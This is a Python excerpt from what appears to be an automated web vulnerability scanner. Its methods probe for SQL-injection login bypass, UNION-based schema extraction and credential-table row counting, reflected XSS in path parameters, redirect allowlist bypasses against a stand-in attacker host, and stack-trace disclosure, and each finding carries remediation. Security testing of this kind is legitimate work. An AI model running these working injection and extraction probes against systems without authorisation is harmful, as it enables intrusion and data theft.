    # -- SQLi authentication bypass --------------------------------------

    async def _login_sqli(self, session, discovered, netloc):
        from .auth_flow import extract_token

        candidates = []
        seen = set()
        for e in discovered:
            url = e["url"].split("?")[0]
            if urlparse(url).netloc != netloc or url in seen:
                continue
            segs = [s.lower() for s in urlparse(url).path.split("/") if s]
            if not segs or segs[-1] not in _LOGIN_SEGMENTS:
                continue
            if any(s in ("passkey", "oauth", "sso", "saml")
                   for s in segs):
                continue
            seen.add(url)
            # Bundle method labels/params are unreliable; rank API
            # paths over SPA client routes (/login) instead.
            path = urlparse(url).path.lower()
            score = 2 if path.startswith(("/api/", "/rest/", "/v1/",
                                          "/v2/", "/auth/")) else 0
            candidates.append((score, url, e))
        candidates.sort(key=lambda t: -t[0])
        for _score, url, entry in candidates[:2]:
            # Send every identifier alias: discovered param lists are
            # polluted with JS identifiers and cannot be trusted to
            # name the field the server actually reads.
            user_field = "email/username"
            control = {"email": "wr-nonexistent-7f9b@example.invalid",
                       "username": "wr-nonexistent-7f9b",
                       "password": "Wr-wrong-7f9b!"}
            c_status, c_body, c_headers = await self._post_json(
                session, url, control)
            if extract_token(c_body) or c_status == 0:
                continue  # control must fail cleanly
            for payload in _SQLI_LOGIN_PAYLOADS:
                status, body, headers = await self._post_json(
                    session, url,
                    {"email": payload, "username": payload,
                     "password": "Wr-wrong-7f9b!"})
                token = extract_token(body)
                cookie = headers.get("set-cookie", "")
                session_cookie = bool(re.search(
                    r"(session|auth|token|jwt|sid)=", cookie,
                    re.IGNORECASE))
                if status >= 400 or not (token or session_cookie):
                    continue
                path = urlparse(url).path
                quote_text = '"token"' if '"token"' in body else \
                    "Set-Cookie"
                self._add_finding(Finding(
                    severity=Severity.CRITICAL, category="cold_proof",
                    title=f"SQL Injection Authentication Bypass: {path}",
                    description=(
                        "A tautology payload in the login identifier "
                        "field issued an authenticated token/session "
                        "while a wrong-credential control was rejected "
                        f"(HTTP {c_status}). The token is redacted."),
                    evidence=(
                        f"POST {path} control -> {c_status} no token; "
                        f"{user_field}={payload!r} -> {status} "
                        "token/session issued (redacted)"),
                    url=url, confidence="VERIFIED",
                    remediation="Use parameterized queries for "
                                "authentication lookups; never "
                                "interpolate credentials into SQL.",
                    metadata={
                        "cwe": "CWE-89", "parameter": user_field,
                        "payload": payload,
                        "control_status": c_status,
                        "proof": self._proof(
                            url, status, body, quote_text,
                            f"Control login HTTP {c_status} without "
                            f"token; tautology login HTTP {status} "
                            "with token/session issued.",
                            {"parameter": user_field,
                             "payload": payload,
                             "control_status": c_status},
                            snippet=(f'{{"{user_field}": "{payload}", '
                                     f'"response": {{"token": '
                                     f'"<redacted>", "status": '
                                     f'{status}}}}}' if token else
                                     "Set-Cookie: <redacted>"),
                            method="POST"),
                        "proof_attached": True,
                    }))
                break

    # -- UNION SQLi proof deepening ----------------------------------------

    async def _union_sqli(self, session, discovered, netloc):
        candidates = []
        seen = set()
        for e in discovered:
            url = e["url"].split("?")[0]
            if urlparse(url).netloc != netloc or url in seen:
                continue
            # Method labels from bundle discovery are unreliable
            # (a GET search can arrive labelled DELETE); the probe
            # is a plain GET either way.
            path = urlparse(url).path.lower()
            params = [str(p) for p in e.get("params") or []]
            param = next((want for want in
                          ("q", "query", "search", "keyword", "term",
                           "name")
                          for p in params if p.lower() == want), None)
            if param is None and "search" in path:
                param = "q"
            if param is None or "search" not in path:
                continue
            seen.add(url)
            score = 2 if path.startswith(("/api/", "/rest/", "/v1/",
                                          "/v2/")) else 0
            candidates.append((score, url, param))
        candidates.sort(key=lambda t: -t[0])
        for _score, url, param in candidates[:2]:
            await self._union_one(session, url, param)

    async def _union_probe(self, session, url, param, value):
        sep = "&" if "?" in url else "?"
        probe_url = f"{url}{sep}{param}={quote(value, safe='')}"
        status, body, _ct = await self._get(session, probe_url)
        return probe_url, status, body

    async def _union_one(self, session, url, param):
        # Shape detection: the right embedding shape answers a
        # 1-column UNION with a column-count error (or the marker);
        # wrong shapes are generic syntax errors / empty results.
        shape = None
        count = None
        position = None
        for cand_shape in _UNION_SHAPES:
            value = (f"{cand_shape} UNION SELECT "
                     f"'{_UNION_MARKER}'-- ")
            _u, status, body = await self._union_probe(
                session, url, param, value)
            if _UNION_MARKER in body and status == 200:
                shape, count, position = cand_shape, 1, 0
                break
            if _COLUMN_COUNT_RE.search(body or ""):
                shape = cand_shape
                break
        if shape is None:
            return
        if count is None:
            # Column count via the error oracle with NULL fillers:
            # every wrong count emits a column-count error, the right
            # count loses it. An all-marker row must not gate this --
            # the marker landing in a typed column (JSON text the
            # handler parses per row, a date, ...) 500s the response
            # at exactly the correct count. NULL is type-agnostic in
            # UNION type resolution and inert in typed columns. A
            # non-200 candidate (handler chokes on the all-NULL row)
            # is accepted only bracketed: the next count must restore
            # the column-count error, so a generic 500 run of unknown
            # origin never becomes a count.
            candidate = None
            for n in range(2, 14):
                cols = ",".join(["NULL"] * n)
                _u, status, body = await self._union_probe(
                    session, url, param,
                    f"{shape} UNION SELECT {cols}-- ")
                if _COLUMN_COUNT_RE.search(body or ""):
                    if candidate is not None:
                        count = candidate
                        break
                    continue
                if status == 200:
                    count = n
                    break
                if candidate is None and status != 0:
                    candidate = n
            if count is None:
                return
        # Single reflecting position: marker there, inert fillers
        # elsewhere, so no typed column ever receives the marker.
        # Name/title-like early positions first, id-like position 0
        # last (numeric coercion can swallow a string marker there,
        # and schema text would not survive it either). If NULL
        # fillers never yield a 200 (handler chokes on NULLs), retry
        # once with a typed filler that is valid JSON text.
        filler = "NULL"
        if position is None:
            order = [p for p in (1, 2) if p < count] + \
                list(range(3, count)) + [0]
            for cand_filler in ("NULL", "'[]'"):
                saw_200 = False
                for pos in order:
                    cols = [cand_filler] * count
                    cols[pos] = f"'{_UNION_MARKER}'"
                    _u, status, body = await self._union_probe(
                        session, url, param,
                        f"{shape} UNION SELECT {','.join(cols)}-- ")
                    if status == 200:
                        saw_200 = True
                        if _UNION_MARKER in body:
                            position, filler = pos, cand_filler
                            break
                if position is not None or saw_200:
                    break
            if position is None:
                return
        path = urlparse(url).path
        # Schema extraction (SQLite first, then information_schema):
        # the schema expression occupies one position at a time,
        # starting at the reflecting position. A position that
        # reflects a short marker can still 500 on schema text --
        # handlers that transform name/description-like columns
        # (i18n lookup, truncation, templating) may throw on long
        # DDL there while a plain string/numeric column passes it
        # through -- so walk positions until one returns the schema.
        # A source the database says does not exist is dead after
        # one probe; other errors keep the position walk going.
        schema_body = ""
        schema_url = ""
        schema_status = 0
        schema_source = ""
        positions = [position] + [p for p in
                                  ([p for p in (1, 2) if p < count] +
                                   list(range(3, count)) + [0])
                                  if p != position]
        fillers = [filler] + (["'[]'"] if filler == "NULL" else [])
        for cand_filler in fillers:
            if schema_body:
                break
            for expr, source in (
                    (f"'{_UNION_MARKER}:'||sql", "sqlite_master"),
                    (f"CONCAT('{_UNION_MARKER}:',table_name)",
                     "information_schema.tables")):
                if schema_body:
                    break
                for pos in positions:
                    cols = [cand_filler] * count
                    cols[pos] = expr
                    probe_url, status, body = await self._union_probe(
                        session, url, param,
                        f"{shape} UNION SELECT {','.join(cols)} "
                        f"FROM {source}-- ")
                    if status == 200 and (
                            "CREATE TABLE" in body
                            if source == "sqlite_master"
                            else re.search(
                                _UNION_MARKER + r":[A-Za-z_]\w*", body)):
                        schema_url, schema_status, schema_body = \
                            probe_url, status, body
                        schema_source = source
                        position, filler = pos, cand_filler
                        break
                    if re.search(r"no such table|doesn'?t exist|"
                                 r"does not exist|unknown table",
                                 body or "", re.IGNORECASE):
                        break  # source dead on this dialect
        if not schema_body:
            return
        tables = sorted(set(re.findall(
            r"CREATE TABLE\s+(?:IF NOT EXISTS\s+)?[`\"']?(\w+)",
            schema_body, re.IGNORECASE)))
        if not tables and schema_source != "sqlite_master":
            tables = sorted(set(re.findall(
                _UNION_MARKER + r":([A-Za-z_]\w*)", schema_body)))
        quote_text = "CREATE TABLE" if "CREATE TABLE" in schema_body \
            else f"{_UNION_MARKER}:{tables[0]}" if tables \
            else _UNION_MARKER
        self._add_finding(Finding(
            severity=Severity.CRITICAL, category="cold_proof",
            title=f"SQL Injection Database Schema Extraction: {path}",
            description=(
                f"UNION-based extraction via {param} ({count} columns) "
                f"returned the database schema"
                + (f": tables {', '.join(tables[:12])}" if tables
                   else "") + "."),
            evidence=(
                f"GET {path}?{param}=<UNION {count} cols> -> "
                f"{schema_status} schema DDL"
                + (f" for {len(tables)} tables" if tables else "")),
            url=schema_url, confidence="VERIFIED",
            remediation="Use parameterized queries; the search "
                        "parameter must never reach SQL as syntax.",
            metadata={
                "cwe": "CWE-89", "parameter": param,
                "union_columns": count, "union_position": position,
                "tables": tables[:20],
                "proof": self._proof(
                    schema_url, schema_status, schema_body, quote_text,
                    f"Column-count error oracle fixed {count} columns; "
                    f"marker reflected at position {position} with "
                    "inert fillers elsewhere; schema expression in "
                    "that position returned DDL in the search "
                    "response.",
                    {"parameter": param, "union_columns": count,
                     "union_position": position,
                     "tables": tables[:20]}),
                "proof_attached": True,
            }))
        # Credential confirmation when DDL shows a users-like table
        # with identity + password columns. The column names only
        # gate the check: the probe is COUNT(*) in the reflecting
        # position, so no credential value is ever requested,
        # returned, or stored -- only the row count is reported.
        cred = None
        for table, cols in _ddl_tables(schema_body):
            low = [c.lower() for c in cols]
            pw_col = next((cols[i] for i, c in enumerate(low)
                           if "password" in c or c in
                           ("passwd", "pwd", "pass_hash")), None)
            id_col = next((cols[i] for i, c in enumerate(low)
                           if c in ("email", "username", "user_name",
                                    "login")), None)
            if pw_col and id_col and re.search(
                    r"user|account|member|customer|admin", table,
                    re.IGNORECASE):
                cred = (table, id_col, pw_col)
                break
        if not cred:
            return
        table = cred[0]
        count_expr = (f"'{_UNION_MARKER}:'||COUNT(*)"
                      if schema_source == "sqlite_master"
                      else f"CONCAT('{_UNION_MARKER}:',COUNT(*))")
        # Schema position first; walk the rest only if the count
        # row does not come back there.
        probe_url, status, body, m = "", 0, "", None
        for pos in [position] + [p for p in positions
                                 if p != position]:
            cols = [filler] * count
            cols[pos] = count_expr
            probe_url, status, body = await self._union_probe(
                session, url, param,
                f"{shape} UNION SELECT {','.join(cols)} "
                f"FROM {table}-- ")
            if status == 200:
                m = re.search(_UNION_MARKER + r":(\d+)", body)
                if m:
                    position = pos
                    break
        if not m:
            return
        rows = int(m.group(1))
        if rows < 1:
            return
        self._add_finding(Finding(
            severity=Severity.CRITICAL, category="cold_proof",
            title=f"SQL Injection Credential Extraction: {path}",
            description=(
                f"UNION via {param} reached the {table} table: "
                f"COUNT(*) returned {rows} credential rows. Count "
                "only -- no credential values were requested."),
            evidence=(
                f"GET {path}?{param}=<UNION COUNT(*) FROM {table}> "
                f"-> {status} {rows} credential rows (count only)"),
            url=probe_url, confidence="VERIFIED",
            remediation="Use parameterized queries and rotate any "
                        "credentials reachable through this endpoint.",
            metadata={
                "cwe": "CWE-89", "parameter": param, "table": table,
                "credential_rows": rows,
                "union_columns": count, "union_position": position,
                "proof": self._proof(
                    probe_url, status, body,
                    f"{_UNION_MARKER}:{rows}",
                    f"Marker-tagged COUNT(*) from {table} returned "
                    f"{rows} credential rows; no credential values "
                    "were selected.",
                    {"parameter": param, "table": table,
                     "credential_rows": rows}),
                "proof_attached": True,
            }))

    # -- path-parameter reflection -----------------------------------------

    async def _path_reflection(self, session, discovered, netloc):
        candidates = []
        seen = set()
        for e in discovered:
            url = e["url"].split("?")[0]
            if urlparse(url).netloc != netloc:
                continue
            if not re.search(r"/:[A-Za-z_][\w]*$", url):
                continue
            path = urlparse(url).path.lower()
            if not path.startswith(("/api/", "/rest/")):
                continue
            shape = re.sub(r"/:[A-Za-z_][\w]*$", "/:id", url)
            if shape in seen:
                continue
            seen.add(shape)
            score = 0
            if any(k in path for k in ("track", "order", "result",
                                       "lookup", "search")):
                score += 2
            candidates.append((score, url))
        candidates.sort(key=lambda t: -t[0])
        for _score, url in candidates[:3]:
            probe_url = re.sub(r"/:[A-Za-z_][\w]*$",
                               "/" + quote(_REFLECT_PAYLOAD, safe=""),
                               url)
            status, body, ct = await self._get(session, probe_url)
            # JSON serializers escape the payload's quotes but leave
            # the angle brackets raw; both forms are unescaped
            # reflection. \u003c-style encoding is not.
            reflected = next(
                (v for v in (_REFLECT_PAYLOAD,
                             _REFLECT_PAYLOAD.replace('"', '\\"'))
                 if v in body), None)
            if status == 0 or reflected is None:
                continue
            is_html = any(t in (ct or "").lower()
                          for t in ("html", "xhtml", "xml", "svg"))
            path = urlparse(url).path
            self._add_finding(Finding(
                severity=Severity.HIGH if is_html else Severity.MEDIUM,
                category="cold_proof",
                title=(f"Reflected XSS (path parameter): {path}"
                       if is_html else
                       f"Reflected Payload in API Response "
                       f"(path parameter): {path}"),
                description=(
                    "A markup payload supplied as the final path "
                    "segment is reflected unescaped in the response"
                    + (" body (HTML), executing in a victim browser."
                       if is_html else
                       " JSON. Not executable in this response "
                       "context; exploitable if a client renders it "
                       "as HTML.")),
                evidence=(
                    f"GET {path} with iframe-javascript payload -> "
                    f"{status} reflected unescaped "
                    f"({ct or 'unknown content-type'})"),
                url=probe_url,
                confidence="VERIFIED" if is_html else "LIKELY",
                remediation="Contextually encode reflected input; "
                            "validate identifier path parameters "
                            "against their expected format.",
                metadata={
                    "cwe": "CWE-79", "parameter": "path",
                    "proof": self._proof(
                        probe_url, status, body, reflected,
                        "Payload reflected verbatim and unescaped "
                        f"in a {ct or 'unknown'} response."),
                    "proof_attached": True,
                }))


    async def _redirect_allowlist(self, session, discovered) -> None:
        """Substring allowlist bypass on an observed redirect endpoint.

        The surface itself shows an allowed target (e.g.
        ``/redirect?to=https://allowed.example/...``). A plain
        attacker host must be blocked (negative control -- otherwise
        it is a plain open redirect, covered elsewhere); bypass
        shapes embedding the allowed host as a subdomain prefix or
        query value must not redirect to the attacker host.
        """
        attacker = "wr-attacker.example"
        for entry in discovered:
            url = entry.get("url") or ""
            parsed = urlparse(url)
            if "{" in url or not parsed.query:
                continue
            params = dict(parse_qsl(parsed.query, keep_blank_values=True))
            param = next((k for k in params
                          if k.lower() in ("to", "url", "next", "return",
                                           "redirect", "target", "dest",
                                           "destination")), None)
            if not param:
                continue
            allowed_host = urlparse(params[param]).hostname
            if not allowed_host or allowed_host == parsed.hostname:
                continue

            def probe_url(value):
                q = dict(params)
                q[param] = value
                return urlunparse(parsed._replace(query=urlencode(q)))

            async def probe(value):
                status, headers, _ = await self._get_headers(
                    session, probe_url(value))
                loc = headers.get("location", "")
                return status, loc, (urlparse(loc).hostname or "")

            control_status, control_loc, control_host = await probe(
                f"https://{attacker}/")
            if control_host == attacker or control_host.endswith(
                    "." + attacker):
                return  # plain open redirect; not an allowlist bypass
            allowed_url = params[param]
            bypasses = (
                # Full allowed URL embedded in attacker query: beats
                # includes(allowedUrl) allowlists.
                f"https://{attacker}/?x={allowed_url}",
                f"https://{allowed_host}.{attacker}/",
                f"https://{attacker}/?x={allowed_host}",
                f"https://{attacker}/{allowed_host}",
            )
            for value in bypasses:
                status, loc, host = await probe(value)
                if host != attacker and not host.endswith("." + attacker):
                    continue
                path = parsed.path or "/"
                self._add_finding(Finding(
                    severity=Severity.MEDIUM,
                    confidence="VERIFIED",
                    category="cold_proof",
                    title=f"Redirect Allowlist Bypass: {path}",
                    description=(
                        f"{path} allowlists redirect targets by "
                        f"substring: a plain attacker host was blocked "
                        f"(HTTP {control_status}), but a target embedding "
                        f"the allowed host {allowed_host} redirected to "
                        f"the attacker host {host}."),
                    evidence=(
                        f"control to=https://{attacker}/ -> HTTP "
                        f"{control_status} (no attacker redirect)\n"
                        f"bypass to={value} -> HTTP {status} "
                        f"Location: {loc}"),
                    url=probe_url(value),
                    remediation="Parse the redirect target and compare "
                                "its host exactly against the allowlist; "
                                "never substring-match the raw URL.",
                    metadata={
                        "cwe": "CWE-601",
                        "owasp": "A01:2021 Broken Access Control",
                        "parameter": param,
                        "proof": self._proof(
                            probe_url(value), status, loc, loc,
                            "attacker host blocked plain, allowed when "
                            "allowed host embedded",
                            extra={"control_status": control_status,
                                   "allowed_host": allowed_host},
                            snippet=f"Location: {loc}"),
                        "proof_attached": True,
                    },
                ))
                return
            return  # one observed redirect endpoint is enough

    async def _error_disclosure(self, session, origin, urls):
        prefixes = []
        for url in urls:
            segs = [s for s in urlparse(url).path.split("/") if s]
            if segs and segs[0].lower() in ("api", "rest", "graphql"):
                prefix = "/" + segs[0]
                if prefix not in prefixes:
                    prefixes.append(prefix)
        probes = [origin + p + "/wr-nonexistent-probe-7f9b"
                  for p in prefixes[:1]]
        probes.append(origin + "/wr-nonexistent-probe-7f9b")
        for url in probes:
            status, body, _ct = await self._get(session, url)
            m = _STACK_RE.search(body or "")
            if status >= 400 and m:
                quote_text = m.group(0)[:160]
                self._add_finding(Finding(
                    severity=Severity.MEDIUM, category="cold_proof",
                    title="Error Disclosure: Stack Trace in Error Response",
                    description=(
                        "An unexpected-path request returns a server "
                        "stack trace with internal file paths, aiding "
                        "targeted exploitation."),
                    evidence=f"GET {url} -> {status}: {quote_text}",
                    url=url, confidence="VERIFIED",
                    remediation="Return generic error pages in "
                                "production; log stack traces "
                                "server-side only.",
                    metadata={
                        "cwe": "CWE-209",
                        "proof": self._proof(
                            url, status, body, quote_text,
                            "Stack-trace signature in unauthenticated "
                            "error response."),
                        "proof_attached": True,
                    }))
                return
